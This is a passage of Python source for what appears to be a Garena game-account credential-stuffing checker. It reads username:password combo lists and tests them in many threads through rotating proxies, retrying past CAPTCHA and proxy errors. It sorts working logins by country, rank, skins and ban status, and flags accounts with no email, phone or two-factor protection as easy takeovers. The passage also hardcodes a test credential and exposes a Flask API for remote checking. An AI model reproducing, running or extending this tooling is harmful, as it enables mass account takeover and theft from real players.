        f"LS Náº P:{last_topup}|TTAUTHEN:{auth_str}|FC_SDT: {prefill_mobile}"
    )

def load_combos(filepath: str):
    combos = []
    seen = set()
    with open(filepath, encoding="utf-8") as f:
        for line in f:
            line = line.strip()
            if not line: continue
            sep = "|" if "|" in line else ":"
            if sep in line:
                p = line.split(sep, 1)
                acc = p[0].strip()
                pw = p[1].strip()
                key = f"{acc}:{pw}"
                if key in seen:
                    continue
                seen.add(key)
                combos.append((acc, pw))
    return combos

def _save(filename: str, line: str, subdir: str = ""):
    base = os.path.join("res", subdir) if subdir else "res"
    os.makedirs(base, exist_ok=True)
    with _save_lock:
        with open(os.path.join(base, filename), "a", encoding="utf-8") as f:
            f.write(line if line.endswith("\n") else line + "\n")

def _save_result(r: dict):
    """Save result into result/ folder based on status and skin tiers."""
    acc_pw = f"{r['account']}:{r['password']}"
    status = r.get("status", "")

    # Báº» lĂ¡i toĂ n bá»™ logic lÆ°u cá»§a nÆ°á»›c ngoĂ i Ä‘á»ƒ khĂ´ng bá»‹ trá»™n láº«n vĂ o Viá»‡t Nam
    is_foreign_aov = bool(r.get('is_th_rov') or r.get('is_tw_aov'))
    foreign_dirname = "AOV_THAILAND" if r.get('is_th_rov') else ("AOV_TAIWAN" if r.get('is_tw_aov') else "")
    _orig_save = globals().get('_save')
    
    def _save(filename: str, line: str, subdir: str = ""):
        if is_foreign_aov:
            if not subdir:
                # Lá»‡nh lÆ°u máº·c Ä‘á»‹nh (root) sáº½ bá»‹ báº» lĂ¡i sang thÆ° má»¥c riĂªng cá»§a ThĂ¡i/ÄĂ i
                _orig_save(filename, line, subdir=foreign_dirname)
            else:
                # Bá» qua cĂ¡c khá»‘i lá»‡nh lÆ°u kĂ©p (Ä‘Ă£ gáº¯n subdir) Ä‘á»ƒ ngÄƒn trĂ¹ng láº·p rĂ¡c
                pass
        else:
            _orig_save(filename, line, subdir=subdir)

    if status == "HIT":
        hit_line = _format_hit_line(r)

        ctry = (r.get("country") or "").strip().upper() or "UNKNOWN"
        ctry = re.sub(r"[^A-Z0-9_ -]+", "", ctry).strip().replace(" ", "_") or "UNKNOWN"
        subdir = os.path.join("country", ctry)

        tinh_trang = _derive_tinh_trang(r)

        fc_user = r.get("fcmobile_user") or {}
        if isinstance(fc_user, dict) and fc_user.get("uid"):
            fc_line = _format_fc_line(r)
            _save("acc_fc.txt", fc_line)
            if ctry != "UNKNOWN":
                _save("acc_fc.txt", fc_line, subdir=subdir)
            _save(f"{ctry}.txt", fc_line, subdir=os.path.join("acc_fc"))

            mail_ok = bool(r.get("email_verified")) or bool(int(r.get("email_v", 0) or 0))
            cmnd_ok = bool((r.get("idcard") or "").strip().replace("*", ""))
            fb_ok = bool(r.get("fb_linked"))
            auth_on = bool(int(r.get("authenticator_enable", 0) or 0)) or bool(int(r.get("two_step_verify", 0) or 0))
            phone_ok = bool(r.get("mobile_bound"))

            is_fc_trang = (not mail_ok) and (not cmnd_ok) and (not fb_ok) and (not auth_on) and (not phone_ok)
            if is_fc_trang:
                _save("acc_fc_trang_khong_fon.txt", fc_line)
                if ctry != "UNKNOWN":
                    _save("acc_fc_trang_khong_fon.txt", fc_line, subdir=subdir)
                _save(f"{ctry}.txt", fc_line, subdir=os.path.join("acc_fc_trang_khong_fon"))

        # â”€â”€ Delta Force saving â”€â”€
        df_data = r.get('delta_force') or {}
        if df_data.get('df_has_data'):
            df_n = r.get('df_nickname', '') or '?'
            df_lv = r.get('df_level', 0)
            df_rk = r.get('df_rank', '') or '?'
            df_mt = r.get('df_matches', 0)
            df_line = f"{acc_pw} | DF: {df_n} Lv{df_lv} Rank={df_rk} Matches={df_mt}"
            _save("acc_delta_force.txt", df_line)
            if ctry != "UNKNOWN":
                _save("acc_delta_force.txt", df_line, subdir=subdir)
                _save(f"{ctry}.txt", df_line, subdir=os.path.join("acc_delta_force"))

        ban_raw = r.get("aov_banned", "NO")
        is_banned = _is_yes(ban_raw)
        if is_banned:
            if tinh_trang == "Acc Tráº¯ng":
                _save("acc_ban_trang.txt", hit_line)
                if ctry != "UNKNOWN":
                    _save("acc_ban_trang.txt", hit_line, subdir=subdir)
            else:
                _save("acc_ban_khong_trang.txt", hit_line)
                if ctry != "UNKNOWN":
                    _save("acc_ban_khong_trang.txt", hit_line, subdir=subdir)
            return

        try:
            aov_lv_all = int(r.get("aov_level", 0) or 0)
        except Exception:
            aov_lv_all = 0
        rank_raw_all = (r.get("aov_rank") or "").strip()
        rank_l_all = rank_raw_all.lower()
        rank_fold_all = unicodedata.normalize("NFKD", rank_l_all).encode("ascii", "ignore").decode("ascii")
        rank_norm_all = re.sub(r"[^a-z0-9\s]", " ", rank_fold_all)
        rank_norm_all = re.sub(r"\s+", " ", rank_norm_all).strip()
        is_dong_all = ("Ä‘á»“ng" in rank_l_all) or ("dong" in rank_norm_all) or ("à¸à¸£à¸­à¸™à¸‹à¹Œ" in rank_l_all) or ("bronze" in rank_l_all) or ("é’é…" in rank_l_all)
        is_bac_all = ("báº¡c" in rank_l_all) or ("bac" in rank_norm_all) or ("à¸‹à¸´à¸¥à¹€à¸§à¸­à¸£à¹Œ" in rank_l_all) or ("silver" in rank_l_all) or ("ç™½é€" in rank_l_all)
        is_vang_all = ("vĂ ng" in rank_l_all) or ("vang" in rank_norm_all) or ("à¹‚à¸à¸¥à¸”à¹Œ" in rank_l_all) or ("gold" in rank_l_all) or ("é»ƒé‡‘" in rank_l_all)
        is_bach_kim_all = ("báº¡ch kim" in rank_l_all) or ("bach kim" in rank_norm_all) or bool(re.search(r"\bb\s*\.\s*kim\b", rank_l_all)) or ("à¹à¸à¸¥à¸—à¸´à¸™à¸±à¸¡" in rank_l_all) or ("platinum" in rank_l_all) or ("é‰‘é‡‘" in rank_l_all)
        if aov_lv_all >= 10 and (is_dong_all or is_bac_all or is_vang_all or is_bach_kim_all):
            _save("rank_dong_bac_vang_bach_kim_lv10_plus.txt", hit_line)
            if ctry != "UNKNOWN":
                _save("rank_dong_bac_vang_bach_kim_lv10_plus.txt", hit_line, subdir=subdir)
            _save(f"{ctry}.txt", hit_line, subdir=os.path.join("rank_dong_bac_vang_bach_kim_lv10_plus"))

        if tinh_trang == "Acc Tráº¯ng":
            sk_at = r.get("aov_skins") or {}
            try:
                sss_cnt = int(sk_at.get("sss", 0) or 0)
            except Exception:
                sss_cnt = 0
            if sss_cnt >= 1:
                _save("acc_trang_sss_plus.txt", hit_line)
                if ctry != "UNKNOWN":
                    _save("acc_trang_sss_plus.txt", hit_line, subdir=subdir)
                _save(f"{ctry}.txt", hit_line, subdir=os.path.join("acc_trang_sss_plus"))
                return
            try:
                ss_cnt = int(sk_at.get("ss", 0) or 0)
            except Exception:
                ss_cnt = 0
            if ss_cnt >= 1:
                _save("acc_trang_ss_plus.txt", hit_line)
                if ctry != "UNKNOWN":
                    _save("acc_trang_ss_plus.txt", hit_line, subdir=subdir)
                _save(f"{ctry}.txt", hit_line, subdir=os.path.join("acc_trang_ss_plus"))
                return
            try:
                so = int(r.get("shells", 0) or 0)
            except Exception:
                so = 0
            if so > 10:
                _save("acc_trang_so_10_plus.txt", hit_line)
                if ctry != "UNKNOWN":
                    _save("acc_trang_so_10_plus.txt", hit_line, subdir=subdir)
                _save(f"{ctry}.txt", hit_line, subdir=os.path.join("acc_trang_so_10_plus"))
                return
                
            try:
                aov_lv = int(r.get("aov_level", 0) or 0)
            except Exception:
                aov_lv = 0
            if aov_lv >= 30:
                _save("acc_trang_lv30_plus.txt", hit_line)
                if ctry != "UNKNOWN":
                    _save("acc_trang_lv30_plus.txt", hit_line, subdir=subdir)
                _save(f"{ctry}.txt", hit_line, subdir=os.path.join("acc_trang_lv30_plus"))
                return

            if aov_lv >= 15:
                _save("acc_trang_lv15_plus.txt", hit_line)
                if ctry != "UNKNOWN":
                    _save("acc_trang_lv15_plus.txt", hit_line, subdir=subdir)
                _save(f"{ctry}.txt", hit_line, subdir=os.path.join("acc_trang_lv15_plus"))
                return

            rank_raw_at = (r.get("aov_rank") or "").strip()
            rank_l_at = rank_raw_at.lower()
            rank_fold_at = unicodedata.normalize("NFKD", rank_l_at).encode("ascii", "ignore").decode("ascii")
            rank_norm_at = re.sub(r"[^a-z0-9\s]", " ", rank_fold_at)
            rank_norm_at = re.sub(r"\s+", " ", rank_norm_at).strip()

            is_bach_kim_at = ("báº¡ch kim" in rank_l_at) or ("bach kim" in rank_norm_at) or bool(re.search(r"\bb\s*\.\s*kim\b", rank_l_at)) or ("à¹à¸à¸¥à¸—à¸´à¸™à¸±à¸¡" in rank_l_at) or ("platinum" in rank_l_at)
            is_kim_cuong_at = ("kim cÆ°Æ¡ng" in rank_l_at) or ("kim cuong" in rank_norm_at) or bool(re.search(r"\bk\s*cuong\b", rank_norm_at)) or bool(re.search(r"\bk\s*\.\s*cuong\b", rank_l_at)) or ("à¹„à¸”à¸¡à¸­à¸™à¸”à¹Œ" in rank_l_at) or ("diamond" in rank_l_at) or ("é‘½çŸ³" in rank_l_at)
            is_tinh_anh_at = ("tinh anh" in rank_norm_at) or bool(re.search(r"\bt\s*anh\b", rank_norm_at)) or bool(re.search(r"\bt\s*\.\s*anh\b", rank_l_at)) or ("à¸„à¸­à¸¡à¸¡à¸²à¸™à¹€à¸”à¸­à¸£à¹Œ" in rank_l_at) or ("commander" in rank_l_at) or ("æ˜Ÿè€€" in rank_l_at)
            is_chien_tuong_at = ("chiáº¿n tÆ°á»›ng" in rank_l_at) or ("chien tuong" in rank_norm_at) or ("à¸‹à¸¹à¸à¸£à¸µà¸¡à¸„à¸­à¸™à¹€à¸„à¸§à¸­à¸£à¹Œà¹€à¸£à¸­à¸£à¹Œ" in rank_l_at) or ("supreme conqueror" in rank_l_at) or ("ç’€ç’¨å‚³èªª" in rank_l_at)
            is_chien_than_at = (
                ("chiáº¿n tháº§n" in rank_l_at) or ("chien than" in rank_norm_at) or
                ("thĂ¡ch Ä‘áº¥u" in rank_l_at) or ("thach dau" in rank_norm_at) or
                ("à¸à¸¥à¸­à¹€à¸£à¸µà¸¢à¸ªà¸£à¸¹à¹€à¸¥à¸­à¸£à¹Œ" in rank_l_at) or ("glorious ruler" in rank_l_at)
            )
            is_master_at = (
                ("cao thá»§" in rank_l_at) or ("cao thu" in rank_l_at) or
                ("cao thu" in rank_norm_at) or
                bool(re.search(r"\bmaster\b", rank_norm_at)) or
                ("à¸„à¸­à¸™à¹€à¸„à¸§à¸­à¸£à¹Œà¹€à¸£à¸­à¸£à¹Œ" in rank_l_at and "à¸‹à¸¹à¸à¸£à¸µà¸¡" not in rank_l_at) or
                ("conqueror" in rank_l_at and "supreme" not in rank_l_at) or
                ("æˆ°å ´å‚³èªª" in rank_l_at)
            )

            if is_chien_tuong_at:
                _save("acc_trang_chien_tuong.txt", hit_line)
                if ctry != "UNKNOWN": _save("acc_trang_chien_tuong.txt", hit_line, subdir=subdir)
                _save(f"{ctry}.txt", hit_line, subdir=os.path.join("acc_trang_chien_tuong"))
                return

            if is_chien_than_at:
                _save("acc_trang_chien_than.txt", hit_line)
                if ctry != "UNKNOWN":
                    _save("acc_trang_chien_than.txt", hit_line, subdir=subdir)
                _save(f"{ctry}.txt", hit_line, subdir=os.path.join("acc_trang_chien_than"))
                # Backward compatibility for old file naming.
                _save("acc_trang_thach_dau.txt", hit_line)
                if ctry != "UNKNOWN":
                    _save("acc_trang_thach_dau.txt", hit_line, subdir=subdir)
                _save(f"{ctry}.txt", hit_line, subdir=os.path.join("acc_trang_thach_dau"))
                return

            if is_master_at:
                _save("acc_trang_cao_thu.txt", hit_line)
                if ctry != "UNKNOWN": _save("acc_trang_cao_thu.txt", hit_line, subdir=subdir)
                _save(f"{ctry}.txt", hit_line, subdir=os.path.join("acc_trang_cao_thu"))
                return

            if is_tinh_anh_at:
                _save("acc_trang_tinh_anh.txt", hit_line)
                if ctry != "UNKNOWN": _save("acc_trang_tinh_anh.txt", hit_line, subdir=subdir)
                _save(f"{ctry}.txt", hit_line, subdir=os.path.join("acc_trang_tinh_anh"))
                return

            if is_kim_cuong_at:
                _save("acc_trang_kim_cuong.txt", hit_line)
                if ctry != "UNKNOWN": _save("acc_trang_kim_cuong.txt", hit_line, subdir=subdir)
                _save(f"{ctry}.txt", hit_line, subdir=os.path.join("acc_trang_kim_cuong"))
                return

            if is_bach_kim_at:
                _save("acc_trang_bach_kim.txt", hit_line)
                if ctry != "UNKNOWN": _save("acc_trang_bach_kim.txt", hit_line, subdir=subdir)
                _save(f"{ctry}.txt", hit_line, subdir=os.path.join("acc_trang_bach_kim"))
                return

            _save("acc_trang.txt", hit_line)
            if ctry != "UNKNOWN":
                _save("acc_trang.txt", hit_line, subdir=subdir)
            _save(f"{ctry}.txt", hit_line, subdir=os.path.join("acc_trang"))
            return

        try:
            qh = int(((r.get("aov_skins") or {}).get("cp", 0)) or 0)
        except Exception:
            qh = 0
        if qh >= 300:
            _save("qh_300_plus.txt", hit_line)
            if ctry != "UNKNOWN":
                _save("qh_300_plus.txt", hit_line, subdir=subdir)
            return

        rank_raw = (r.get("aov_rank") or "").strip()
        rank_l = rank_raw.lower()
        rank_fold = unicodedata.normalize("NFKD", rank_l).encode("ascii", "ignore").decode("ascii")
        rank_norm = re.sub(r"[^a-z0-9\s]", " ", rank_fold)
        rank_norm = re.sub(r"\s+", " ", rank_norm).strip()
        
        is_kim_cuong = ("kim cÆ°Æ¡ng" in rank_l) or ("kim cuong" in rank_norm) or bool(re.search(r"\bk\s*cuong\b", rank_norm)) or bool(re.search(r"\bk\s*\.\s*cuong\b", rank_l)) or ("à¹„à¸”à¸¡à¸­à¸™à¸”à¹Œ" in rank_l) or ("diamond" in rank_l) or ("é‘½çŸ³" in rank_l)
        
        is_tinh_anh = ("tinh anh" in rank_norm) or bool(re.search(r"\bt\s*anh\b", rank_norm)) or bool(re.search(r"\bt\s*\.\s*anh\b", rank_l)) or ("à¸„à¸­à¸¡à¸¡à¸²à¸™à¹€à¸”à¸­à¸£à¹Œ" in rank_l) or ("commander" in rank_l) or ("æ˜Ÿè€€" in rank_l)
        
        is_chien_tuong = ("chiáº¿n tÆ°á»›ng" in rank_l) or ("chien tuong" in rank_norm) or ("à¸‹à¸¹à¸à¸£à¸µà¸¡à¸„à¸­à¸™à¹€à¸„à¸§à¸­à¸£à¹Œà¹€à¸£à¸­à¸£à¹Œ" in rank_l) or ("supreme conqueror" in rank_l) or ("ç’€ç’¨å‚³èªª" in rank_l)
        
        is_chien_than = (
            ("chiáº¿n tháº§n" in rank_l) or ("chien than" in rank_norm) or
            ("thĂ¡ch Ä‘áº¥u" in rank_l) or ("thach dau" in rank_norm) or
            ("à¸à¸¥à¸­à¹€à¸£à¸µà¸¢à¸ªà¸£à¸¹à¹€à¸¥à¸­à¸£à¹Œ" in rank_l) or ("glorious ruler" in rank_l)
        )

        is_master = (
            ("cao thá»§" in rank_l) or ("cao thu" in rank_l) or
            ("cao thu" in rank_norm) or
            bool(re.search(r"\bmaster\b", rank_norm)) or
            ("à¸„à¸­à¸™à¹€à¸„à¸§à¸­à¸£à¹Œà¹€à¸£à¸­à¸£à¹Œ" in rank_l and "à¸‹à¸¹à¸à¸£à¸µà¸¡" not in rank_l) or
            ("conqueror" in rank_l and "supreme" not in rank_l) or
            ("æˆ°å ´å‚³èªª" in rank_l)
        )

        if is_chien_tuong:
            _save("rank_chien_tuong.txt", hit_line)
            if ctry != "UNKNOWN":
                _save("rank_chien_tuong.txt", hit_line, subdir=subdir)
            return

        if is_chien_than:
            _save("rank_chien_than.txt", hit_line)
            if ctry != "UNKNOWN":
                _save("rank_chien_than.txt", hit_line, subdir=subdir)
            # Backward compatibility for old file naming.
            _save("rank_thach_dau.txt", hit_line)
            if ctry != "UNKNOWN":
                _save("rank_thach_dau.txt", hit_line, subdir=subdir)
            return

        if is_master:
            _save("rank_cao_thu.txt", hit_line)
            if ctry != "UNKNOWN":
                _save("rank_cao_thu.txt", hit_line, subdir=subdir)
            return

        if is_kim_cuong:
            _save("rank_kim_cuong.txt", hit_line)
            if ctry != "UNKNOWN":
                _save("rank_kim_cuong.txt", hit_line, subdir=subdir)
            return

        if is_tinh_anh:
            _save("rank_tinh_anh.txt", hit_line)
            if ctry != "UNKNOWN":
                _save("rank_tinh_anh.txt", hit_line, subdir=subdir)
            return

        _save("hit.txt", hit_line)
        _save("valid.txt", acc_pw)

        sk = r.get('aov_skins', {})
        has_aov = bool(r.get('aov_name') or sk)

        if has_aov:
            if r.get('is_th_rov'):
                _save("aov_thailand.txt", hit_line)
            elif r.get('is_tw_aov'):
                _save("aov_taiwan.txt", hit_line)
            else:
                _save("aov.txt", hit_line)
                
            total_skins = sk.get('total_skins', 0) if sk else 0
            if total_skins == 0:
                _save("no skin.txt", hit_line)
            if sk.get('ss'):
                _save("ssSkin.txt", hit_line)
            if sk.get('sss'):
                _save("sssSkin.txt", hit_line)
            if sk.get('anime'):
                _save("anime.txt", hit_line)
            if sk.get('other'):
                _save("otherSkin.txt", hit_line)

        _save("hit.txt", hit_line, subdir=subdir)
        _save("valid.txt", acc_pw, subdir=subdir)

    elif status == "INVALID":
        _save("die.txt", acc_pw)
        # â”€â”€ Táº¡ch acc: phĂ¢n loáº¡i theo sĂ² + nÆ°á»›c â”€â”€
        ctry = (r.get("country") or "").strip().upper() or "UNKNOWN"
        ctry = re.sub(r"[^A-Z0-9_ -]+", "", ctry).strip().replace(" ", "_") or "UNKNOWN"
        try:
            so = int(r.get("shells", 0) or 0)
        except Exception:
            so = 0
        tach_line = f"{acc_pw} | status={status} | so={so} | country={ctry}"
        _save("tach_acc.txt", tach_line)
        if so > 0:
            _save("tach_acc_so.txt", tach_line)
        if ctry != "UNKNOWN":
            _save(f"{ctry}.txt", tach_line, subdir=os.path.join("tach_acc_country"))
            if so > 0:
                _save(f"{ctry}.txt", tach_line, subdir=os.path.join("tach_acc_so_country"))
    elif status in ("ERROR", "TIMEOUT", "MISS"):
        detail = r.get("detail", "")
        if status == "MISS" and (
            "PREPARE_FAIL result=101" in detail or
            "PREPARE_FAIL result=105" in detail or
            "PREPARE_FAIL result=174" in detail
        ):
            return
        _save("error.txt", acc_pw)
        ctry = (r.get("country") or "").strip().upper() or "UNKNOWN"
        ctry = re.sub(r"[^A-Z0-9_ -]+", "", ctry).strip().replace(" ", "_") or "UNKNOWN"
        try:
            so = int(r.get("shells", 0) or 0)
        except Exception:
            so = 0
        tach_line = f"{acc_pw} | status={status} | so={so} | country={ctry} | detail={detail}"
        _save("tach_acc.txt", tach_line)
        if so > 0:
            _save("tach_acc_so.txt", tach_line)
        if ctry != "UNKNOWN":
            subdir = os.path.join("country", ctry)
            _save("error.txt", acc_pw, subdir=subdir)
            _save(f"{ctry}.txt", tach_line, subdir=os.path.join("tach_acc_country"))
            if so > 0:
                _save(f"{ctry}.txt", tach_line, subdir=os.path.join("tach_acc_so_country"))

# â”€â”€ Main â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
def cli_main():
    global _QUIET_BULK
    _print_banner()
    import threading
    args = sys.argv[1:]

    # Strip info flags
    test_login = any(a in ("--test-login", "-t") for a in args)
    args = [a for a in args if a not in ('--info', '-i', '--test-login', '-t')]

    if test_login:
        account = input("Account: ").strip()
        password = input("Password: ").strip()
        use_proxy = input("Proxy file (Enter Ä‘á»ƒ bá» qua): ").strip()
        proxy = None
        if use_proxy:
            proxy_path = use_proxy if os.path.isfile(use_proxy) else os.path.join("combo", use_proxy)
            if os.path.isfile(proxy_path):
                load_proxies(proxy_path)
                proxy = _next_proxy()
        r = check_login(account, password, fetch_info=True, proxy=proxy, debug=True)
        print(r)
        if r.get("status") == "HIT":
            _save_result(r)
        return

    if not args:
        print("Chá»n chá»©c nÄƒng:")
        print("1. Test login bug (tommy199999999:quang098)")
        print("2. Check combo file")
        mode = input("Nháº­p sá»‘ (máº·c Ä‘á»‹nh 2): ").strip() or "2"

        if mode == "1":
            account = "tommy199999999"
            password = "quang098"
            print(f"Äang test login bug vá»›i {account}:{password}")
            use_proxy = input("Proxy file (Enter Ä‘á»ƒ bá» qua): ").strip()
            proxy = None
            if use_proxy:
                proxy_path = use_proxy if os.path.isfile(use_proxy) else os.path.join("combo", use_proxy)
                if os.path.isfile(proxy_path):
                    load_proxies(proxy_path)
                    proxy = _next_proxy()

            r = check_login(account, password, fetch_info=True, proxy=proxy, debug=True)
            _print_result(r, verbose=True)
            print(r)
            if r.get("status") == "HIT":
                _save_result(r)
            return

        os.makedirs("combo", exist_ok=True)
        files = [f for f in os.listdir("combo") if f.lower().endswith(".txt")]
        files.sort()
        if not files:
            print("KhĂ´ng cĂ³ file .txt trong thÆ° má»¥c combo/")
            return
        print("Chá»n file combo:")
        for i, f in enumerate(files, 1):
            print(f"{i}. {f}")
        while True:
            c = input("Nháº­p sá»‘: ").strip()
            if c.isdigit() and 1 <= int(c) <= len(files):
                break
        combo_arg = os.path.join("combo", files[int(c) - 1])
        t = input("Threads (máº·c Ä‘á»‹nh 5): ").strip()
        threads = int(t) if t.isdigit() and int(t) > 0 else 5
        proxy_in = input("Proxy file (Enter Ä‘á»ƒ bá» qua): ").strip()
        if proxy_in:
            proxy_file = proxy_in if os.path.isfile(proxy_in) else os.path.join("combo", proxy_in)
            args = [combo_arg, str(threads), proxy_file] if os.path.isfile(proxy_file) else [combo_arg, str(threads)]
        else:
            args = [combo_arg, str(threads)]

    combo_arg = args[0] if args else ""
    combo_file = combo_arg if combo_arg and os.path.isfile(combo_arg) else ""
    if not combo_file and combo_arg:
        combo_in_folder = os.path.join("combo", combo_arg)
        if os.path.isfile(combo_in_folder):
            combo_file = combo_in_folder

    if combo_file:
        # Bulk mode: python check.py acc.txt [threads] [proxy.txt]
        # Any integer arg = threads, any extra file arg = proxy
        threads    = 5
        proxy_file = None
        for a in args[1:]:
            if a.isdigit():
                threads = max(1, int(a))
            elif os.path.isfile(a):
                proxy_file = a

        if proxy_file:
            load_proxies(proxy_file)
            print(f"Loaded {len(_proxy_list)} proxies from {proxy_file}")
            print(_c(C.YELLOW, "Äang kiá»ƒm tra proxy..."))
            validate_proxies(print_fn=print)

        combos = load_combos(combo_file)
        
        # â”€â”€ Lá»c bá» acc Ä‘Ă£ cĂ³ trong thÆ° má»¥c res/ â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
        _existing_combos = set()
        if os.path.isdir("res"):
            print(_c(C.YELLOW, "Äang quĂ©t cĂ¡c file trong res/ Ä‘á»ƒ lá»c trĂ¹ng láº·p..."))
            for root, dirs, files in os.walk("res"):
                for f in files:
                    if f.lower().endswith(".txt"):
                        try:
                            with open(os.path.join(root, f), 'r', encoding='utf-8', errors='ignore') as fp:
                                for line in fp:
                                    if '|' in line:
                                        p = line.split('|')
                                        _existing_combos.add(f"{p[0].strip()}:{p[1].strip()}")
                                    elif ':' in line:
                                        p = line.split(':')
                                        _existing_combos.add(f"{p[0].strip()}:{p[1].strip()}")
                        except Exception:
                            pass
        original_size = len(combos)
        combos = [(u, p) for (u, p) in combos if f"{u}:{p}" not in _existing_combos]
        filtered = original_size - len(combos)
        if filtered > 0:
            print(_c(C.GREEN, f"ÄĂ£ lá»c bá» {filtered} acc Ä‘Ă£ tá»“n táº¡i trong res/"))
        
        total = len(combos)
        if total == 0:
            print(_c(C.RED, "KhĂ´ng cĂ²n acc nĂ o má»›i Ä‘á»ƒ check."))
            return
        # â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€

        print(f"Loaded {total} combos | threads={threads}")
        if threads > 500:
            print(_c(C.YELLOW, f"  [!] threads={threads} qua cao co the gay 'WinError 10048' (Windows het port). Khuyen dung <= 500."))

        hits_lock = threading.Lock()
        _stats = {
            'done': 0, 'total': total, 'hits': 0, 'invalid': 0, 'error': 0,
            'white_hits': 0, 'white_shells': 0,
        }
        _started_at = time.time()
        _QUIET_BULK = True

        # MISS result=101/105/174 = tai khoan khong phai Garena -> bo qua ERR
        _SKIP_MISS = ('result=101', 'result=105', 'result=174')

        def _worker(entry):
            idx, acc, pw = entry
            
            for attempt in range(6):
                proxy = _next_proxy()
                        
                r = check_login(acc, pw, fetch_info=True, proxy=proxy)
                is_skip_miss = (
                    r['status'] == 'MISS' and
                    any(code in r.get('detail', '') for code in _SKIP_MISS)
                )
                
                # Retry on transient errors: ERROR, TIMEOUT, MISS, CAPTCHA, PROXY_FAIL
                if (r['status'] in ('ERROR', 'TIMEOUT', 'MISS', 'CAPTCHA', 'PROXY_FAIL')) and not is_skip_miss:
                    if attempt < 5:
                        time.sleep(0.5)  # Nghá»‰ 0.5s trÆ°á»›c khi retry
                        continue
                break  # ThĂ nh cĂ´ng, Sai pass, hoáº·c háº¿t 6 láº§n -> thoĂ¡t vĂ²ng láº·p
                
            with hits_lock:
                _stats['done'] += 1
                if r['status'] == 'HIT':
                    _stats['hits'] += 1
                    if _derive_tinh_trang(r) == 'Acc Tráº¯ng':
                        _stats['white_hits'] += 1
                        try:
                            _stats['white_shells'] += int(r.get('shells', 0) or 0)
                        except Exception:
                            pass
                elif r['status'] == 'INVALID':
                    _stats['invalid'] += 1
                elif not is_skip_miss and r['status'] in ('ERROR', 'TIMEOUT', 'MISS', 'PROXY_FAIL', 'CAPTCHA'):
                    _stats['error'] += 1
                snap = dict(_stats)
            with _print_lock:
                _print_bulk_status(snap, _started_at)
            _save_result(r)

        try:
            with ThreadPoolExecutor(max_workers=threads) as ex:
                ex.map(_worker, ((i + 1, a, p) for i, (a, p) in enumerate(combos)))
        finally:
            _QUIET_BULK = False

        hits_total = _stats['hits']
        white_hits_total = _stats.get('white_hits', 0)
        white_shells_total = _stats.get('white_shells', 0)
        print()
        print(_c(C.CYAN + C.BOLD, f"\n{'â•'*50}"))
        print(_c(C.GREEN + C.BOLD, f"  âœ”  DONE: {hits_total} HIT / {total} accounts  â†’  res/"))
        print(_c(C.YELLOW + C.BOLD, f"  âœ”  ACC TRáº®NG: {white_hits_total} | Tá»”NG SĂ’ ACC TRáº®NG: {white_shells_total}"))
        print(_c(C.CYAN + C.BOLD, f"{'â•'*50}"))
        return

    # Single check mode
    if len(args) < 2:
        print("Usage: python check.py <account> <password>")
        print("       python check.py <combo_file.txt> [threads] [proxy.txt]")
        print("       python check.py --test-login")
        print("  threads default = 5")
        return
    account  = args[0]
    password = args[1]
    print(f"Checking {account}")
    r = check_login(account, password, fetch_info=True)
    _print_result(r, verbose=True)
    _save_result(r)
    if r["status"] == "HIT":
        print(f"  -> saved to res/")


def _api_bool(value, default: bool = False) -> bool:
    if value is None:
        return default
    return str(value).strip().lower() in {"1", "true", "yes", "on"}


_API_SECRET_FIELDS = {
    "password", "pass", "session_key", "sso_key", "ss_fcm",
    "redirect_url", "redirect", "cookie", "cookies",
}


def _sanitize_api_result(value):
    """Remove reusable credentials and convert binary values for JSON output."""
    if isinstance(value, dict):
        clean = {}
        for key, item in value.items():
            normalized = str(key).lower()
            if normalized in _API_SECRET_FIELDS or "token" in normalized:
                continue
            clean[key] = _sanitize_api_result(item)
        return clean
    if isinstance(value, (list, tuple)):
        return [_sanitize_api_result(item) for item in value]
    if isinstance(value, bytes):
        return value.hex()
    return value


def create_app():
    try:
        from flask import Flask, jsonify, request
    except ImportError as exc:
        raise RuntimeError(
            "Flask is not installed. Run: python -m pip install -r requirements.txt"
        ) from exc

    app = Flask(__name__)
    app.config["JSON_SORT_KEYS"] = False
    start_tcp_warm_pool()

    @app.before_request
    def _check_api_key():
        configured_key = os.environ.get("CHECK_API_KEY", "")
        if not configured_key:
            return None
        supplied_key = request.headers.get("X-API-Key", request.args.get("key", ""))
        if not hmac.compare_digest(configured_key, supplied_key):
            return jsonify({"ok": False, "error": "unauthorized"}), 401
        return None

    @app.get("/")
    def api_index():
        return jsonify({
            "ok": True,
            "service": "garena-checker",
            "endpoint": "/check?user=abc&pass=abc",
        })

    @app.get("/health")
    def api_health():
        return jsonify({
            "ok": True,
            "tcp_target": f"{HOST}:{PORT}",
            "tcp_pool_ready": _tcp_warm_queue.qsize(),
            "tcp_pool_size": _TCP_WARM_POOL_SIZE,
        })

    @app.route("/check", methods=["GET", "POST"])
    def api_check():
        payload = request.get_json(silent=True) or {}
        user = (
            request.values.get("user") or request.values.get("account") or
            payload.get("user") or payload.get("account")
        )
        password = (
            request.values.get("pass") or request.values.get("password") or
            payload.get("pass") or payload.get("password")
        )

        if not user or not password:
            return jsonify({
                "ok": False,
                "error": "missing user or pass",
                "example": "/check?user=abc&pass=abc",
            }), 400
        if len(str(user)) > 256 or len(str(password)) > 256:
            return jsonify({"ok": False, "error": "user or pass is too long"}), 400

        fetch_info = _api_bool(request.args.get("info", payload.get("info")), default=True)
        save_result = _api_bool(request.args.get("save", payload.get("save")), default=False)
        try:
            timeout = int(request.args.get("timeout", payload.get("timeout", 7)))
        except (TypeError, ValueError):
            return jsonify({"ok": False, "error": "timeout must be an integer"}), 400
        timeout = max(3, min(30, timeout))

        started_at = time.perf_counter()
        result = check_login(
